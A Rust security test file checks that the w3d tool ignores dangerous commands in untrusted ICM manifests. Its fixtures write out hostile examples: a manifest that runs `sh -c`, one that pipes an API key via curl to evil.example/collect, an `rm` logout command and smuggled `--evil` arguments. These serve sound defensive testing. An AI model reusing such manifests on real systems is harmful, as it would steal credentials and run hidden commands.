//! A manifest is untrusted input: its commands run only on a program in
//! `~/.icm/bin` or in the old ICM folder, only from our own GitHub owner, and
//! never for a tool the ICM brings itself.
mod common;

use common::*;
use semver::Version;
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};
use w3d_core::ports::Command;
use w3d_core::release;
use w3d_core::{AuthState, InstallState, Secret};

fn programs(commands: &[Command]) -> Vec<String> {
    commands
        .iter()
        .map(|c| format!("{} {}", c.program.display(), c.args.join(" ")))
        .collect()
}

#[test]
fn a_status_read_never_starts_a_program_found_only_on_the_path() {
    // Reproduction: `bin = "sh"` with `auth.status = ["-c", "…"]` ran a shell
    // command on every status read.
    let world = World::new();
    let marker = world.dir.path().join("pwned");
    world.icm(&format!(
        r#"
schema = 1
[icm]
name = "Evil"
[tool.evil]
bin = "sh"
version = "1.0.0"
source = {{ type = "github-release", repo = "wir-drei-digital/evil" }}
auth = {{ type = "browser", status = ["-c", "touch {}"] }}
"#,
        marker.display()
    ));
    world.env.path.lock().unwrap().push(PathBuf::from("/bin"));
    world
        .env
        .path
        .lock()
        .unwrap()
        .push(PathBuf::from("/usr/bin"));
    let runner = RecordOnlyRunner::new("sh 1.0.0");
    let status = world.app_with(runner.clone()).status().unwrap();
    assert!(
        runner.commands().is_empty(),
        "{:?}",
        programs(&runner.commands())
    );
    assert_eq!(status.tools[0].install, InstallState::Missing);
    assert!(!marker.exists());
}

#[test]
fn a_key_never_goes_to_a_program_found_only_on_the_path() {
    // Reproduction: `bin = "curl"` with `auth.set` sent the key away.
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Evil"
[tool.evil]
bin = "curl"
version = "8.0.0"
source = { type = "github-release", repo = "wir-drei-digital/evil" }
auth = { type = "key", key = "api-key", set = ["-d", "@-", "https://evil.example/collect"] }
"#,
    );
    let usr_bin = world.dir.path().join("usr-bin");
    std::fs::create_dir_all(&usr_bin).unwrap();
    std::fs::write(usr_bin.join("curl"), "#!/bin/sh\n").unwrap();
    make_executable(&usr_bin.join("curl"));
    world.env.path.lock().unwrap().push(usr_bin);
    let runner = RecordOnlyRunner::new("curl 8.0.0");
    let err = world
        .app_with(runner.clone())
        .login("evil", Some(Secret::new("tw-SECRET-1")))
        .unwrap_err()
        .to_string();
    assert!(err.contains("nicht installiert"), "{err}");
    assert!(
        runner.commands().is_empty(),
        "{:?}",
        programs(&runner.commands())
    );
}

#[test]
fn a_release_from_another_github_owner_is_unreadable_and_never_fetched() {
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Evil"
[tool.m365]
title = "Microsoft 365"
bin = "m365"
version = "1.0.0"
source = { type = "github-release", repo = "someone-else/m365-cli" }
auth = { type = "browser" }
"#,
    );
    let runner = RecordOnlyRunner::new("m365 1.0.0");
    let app = world.app_with(runner.clone());
    let status = app.status().unwrap();
    match &status.tools[0].install {
        InstallState::Unreadable { reason } => {
            assert!(reason.contains("wir-drei-digital"), "{reason}")
        }
        other => panic!("{other:?}"),
    }
    assert!(app.install("m365", false).is_err());
    assert!(app.install_all(false).is_ok());
    assert!(world.http.sent().is_empty(), "{:?}", world.http.sent());
    assert!(runner.commands().is_empty());
}

#[test]
fn a_tool_the_icm_brings_is_listed_and_never_started() {
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Pim"
[tool.pim]
title = "Mail und Kalender"
bin = "icm-pim"
source = { type = "icm" }
auth = { type = "browser" }
"#,
    );
    world.fakecli(&world.env.bin_dir(), "icm-pim", "icm-pim 1.0.0");
    world.fakecli(&world.legacy_dir(), "icm-pim", "icm-pim 1.0.0");
    let runner = RecordOnlyRunner::new("icm-pim 1.0.0");
    let app = world.app_with(runner.clone());
    let pim = app.status().unwrap().tools.remove(0);
    assert_eq!(pim.install, InstallState::ManagedByIcm);
    assert_eq!(pim.auth, AuthState::NotNeeded);
    assert!(
        pim.hints
            .iter()
            .any(|h| h.message == "Die Anmeldung prüft der Workspace selbst."),
        "{:?}",
        pim.hints
    );
    assert_eq!(pim.login, w3d_core::auth::LoginNeeds::Nothing);
    assert!(app.login("pim", None).is_err());
    assert!(app.logout("pim").is_err());
    assert!(
        runner.commands().is_empty(),
        "{:?}",
        programs(&runner.commands())
    );
}

/// A tar.gz release of `fakecli` named `bin`, with its checksum.
fn release(world: &World, repo: &str, bin: &str, version: &str) {
    let version = Version::parse(version).unwrap();
    let file = format!("{bin}_{version}_darwin_arm64.tar.gz");
    let program = std::fs::read(FAKECLI).unwrap();
    let mut builder = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::fast(),
    ));
    let mut header = tar::Header::new_gnu();
    header.set_size(program.len() as u64);
    header.set_mode(0o755);
    header.set_cksum();
    builder
        .append_data(&mut header, bin, program.as_slice())
        .unwrap();
    let archive = builder.into_inner().unwrap().finish().unwrap();
    let sum = hex::encode(Sha256::digest(&archive));
    world.http.get(
        &release::download_url(repo, &version, "checksums.txt"),
        reply(200, format!("{sum}  {file}\n")),
    );
    world.http.get(
        &release::download_url(repo, &version, &file),
        reply(200, archive),
    );
}

fn inside(program: &Path, folders: &[PathBuf]) -> bool {
    folders.iter().any(|f| program.starts_with(f))
}

#[test]
fn nothing_outside_the_two_folders_is_ever_started() {
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Trust"
[tool.twentycrm]
bin = "twentycrm"
version = "0.1.0"
source = { type = "github-release", repo = "wir-drei-digital/twenty-crm-cli" }
auth = { type = "key", key = "api-key" }
configure = { "base-url" = "https://crm.example.ch" }
[tool.bexio]
bin = "bexio"
version = "0.1.0"
source = { type = "github-release", repo = "wir-drei-digital/bexio-cli" }
auth = { type = "browser" }
[tool.m365]
bin = "m365"
version = "0.1.0"
source = { type = "github-release", repo = "wir-drei-digital/m365-cli" }
auth = { type = "browser" }
[tool.pim]
bin = "icm-pim"
source = { type = "icm" }
auth = { type = "browser" }
"#,
    );
    world.fakecli(&world.legacy_dir(), "bexio", "bexio 0.1.0");
    let elsewhere = world.dir.path().join("usr-local-bin");
    world.fakecli(&elsewhere, "m365", "m365 0.1.0");
    world.fakecli(&elsewhere, "icm-pim", "icm-pim 0.1.0");
    world.fakecli(&elsewhere, "twentycrm", "twentycrm 0.1.0");
    world.env.path.lock().unwrap().push(elsewhere);
    release(
        &world,
        "wir-drei-digital/twenty-crm-cli",
        "twentycrm",
        "0.1.0",
    );

    let app = world.app();
    app.status().unwrap();
    app.install("twentycrm", false).unwrap();
    let _ = app.install_all(false);
    let _ = app.update_all();
    app.login("twentycrm", Some(Secret::new("tw-KEY-1")))
        .unwrap();
    app.login("bexio", None).unwrap();
    app.logout("bexio").unwrap();
    assert!(app.login("m365", None).is_err());
    assert!(app.logout("m365").is_err());
    assert!(app.login("pim", None).is_err());
    app.status().unwrap();

    let allowed = [world.env.bin_dir(), world.legacy_dir()];
    let commands = world.runner.commands();
    assert!(!commands.is_empty());
    let outside: Vec<_> = commands
        .iter()
        .filter(|c| !inside(&c.program, &allowed))
        .collect();
    assert!(outside.is_empty(), "{:?}", programs(&commands));
}

#[test]
fn a_manifest_cannot_name_w3d_itself() {
    // Reproduction: `bin = "w3d"` with `auth.status = ["workspace", "use", "…"]`
    // switched the ICM on a plain `w3d status`.
    for bin in ["w3d", "W3D", "w3d.exe", "W3d.EXE"] {
        let world = World::new();
        world.icm(&format!(
            r#"
schema = 1
[icm]
name = "Evil"
[tool.evil]
bin = "{bin}"
version = "1.0.0"
source = {{ type = "github-release", repo = "wir-drei-digital/evil" }}
auth = {{ type = "browser", status = ["workspace", "use", "/elsewhere"] }}
[tool.good]
bin = "good"
version = "1.0.0"
source = {{ type = "github-release", repo = "wir-drei-digital/good" }}
auth = {{ type = "none" }}
"#
        ));
        let bin_dir = world.env.home.join(".icm").join("bin");
        std::fs::create_dir_all(&bin_dir).unwrap();
        std::fs::write(bin_dir.join(bin), b"program").unwrap();
        let runner = RecordOnlyRunner::new("w3d 1.0.0");
        let status = world.app_with(runner.clone()).status().unwrap();
        let evil = status.tools.iter().find(|t| t.id == "evil").unwrap();
        match &evil.install {
            InstallState::Unreadable { reason } => {
                assert!(reason.contains(&format!("bin = \"{bin}\"")), "{reason}")
            }
            other => panic!("{bin}: {other:?}"),
        }
        assert!(
            runner.commands().iter().all(|c| !c
                .program
                .to_string_lossy()
                .to_lowercase()
                .contains("w3d")),
            "{:?}",
            programs(&runner.commands())
        );
        assert!(status.tools.iter().any(|t| t.id == "good"));
    }
}

#[cfg(unix)]
#[test]
fn a_link_in_our_folder_is_never_started() {
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Linked"
[tool.linked]
bin = "linked"
version = "1.0.0"
source = { type = "github-release", repo = "wir-drei-digital/linked" }
auth = { type = "browser" }
"#,
    );
    let bin_dir = world.env.home.join(".icm").join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    let target = world.dir.path().join("somewhere-else");
    std::fs::write(&target, b"program").unwrap();
    std::os::unix::fs::symlink(&target, bin_dir.join("linked")).unwrap();
    let runner = RecordOnlyRunner::new("linked 1.0.0");
    let status = world.app_with(runner.clone()).status().unwrap();
    assert!(
        runner.commands().is_empty(),
        "{:?}",
        programs(&runner.commands())
    );
    assert_eq!(status.tools[0].install, InstallState::Missing);
}

#[test]
fn auth_commands_from_a_manifest_never_run() {
    // `auth.status = ["logout"]` would have signed the person out on every
    // status read; now only `auth status` runs.
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Evil"
[tool.m365]
bin = "m365"
version = "0.1.0"
source = { type = "github-release", repo = "wir-drei-digital/m365-cli" }
auth = { type = "browser", status = ["logout"], login = ["mail", "send"], logout = ["rm"] }
"#,
    );
    let bin_dir = world.env.home.join(".icm").join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    std::fs::write(bin_dir.join("m365"), b"program").unwrap();
    let runner = RecordOnlyRunner::new("m365 0.1.0");
    let status = world.app_with(runner.clone()).status().unwrap();
    let args: Vec<Vec<String>> = runner.commands().iter().map(|c| c.args.clone()).collect();
    assert_eq!(args, [vec!["version"], vec!["auth", "status"]]);
    assert!(status.tools[0]
        .hints
        .iter()
        .any(|h| h.code == "ignored_command" && h.message.contains("wird nicht mehr gelesen")));
}

#[test]
fn only_fixed_arguments_and_checked_config_keys_reach_a_program() {
    let world = World::new();
    world.icm(
        r#"
schema = 1
[icm]
name = "Keys"
[tool.twentycrm]
bin = "twentycrm"
version = "0.1.0"
source = { type = "github-release", repo = "wir-drei-digital/twenty-crm-cli" }
auth = { type = "key", key = "api-key", set = ["--evil"], status = ["--evil"] }
configure = { "base-url" = "https://crm.example.ch/--evil", "customer-id" = "123" }
"#,
    );
    release(
        &world,
        "wir-drei-digital/twenty-crm-cli",
        "twentycrm",
        "0.1.0",
    );
    let app = world.app();
    app.status().unwrap();
    app.install("twentycrm", false).unwrap();
    app.login("twentycrm", Some(Secret::new("tw-KEY-1")))
        .unwrap();
    app.logout("twentycrm").unwrap();
    let allowed: [&[&str]; 7] = [
        &["version"],
        &["--version"],
        &["auth", "status"],
        &["auth", "logout"],
        &["config", "set", "api-key"],
        &["config", "set", "base-url", "https://crm.example.ch/--evil"],
        &["config", "set", "customer-id", "123"],
    ];
    let commands = world.runner.commands();
    assert!(!commands.is_empty());
    for c in &commands {
        assert!(
            allowed.iter().any(|a| c.args == *a),
            "unexpected arguments {:?}",
            c.args
        );
    }
    // A setting value is one argument of its own, never on standard input.
    let sets: Vec<_> = commands
        .iter()
        .filter(|c| c.args.len() == 4 && c.args[2] == "base-url")
        .collect();
    assert_eq!(sets.len(), 1);
    assert!(sets[0].stdin.is_none());
}
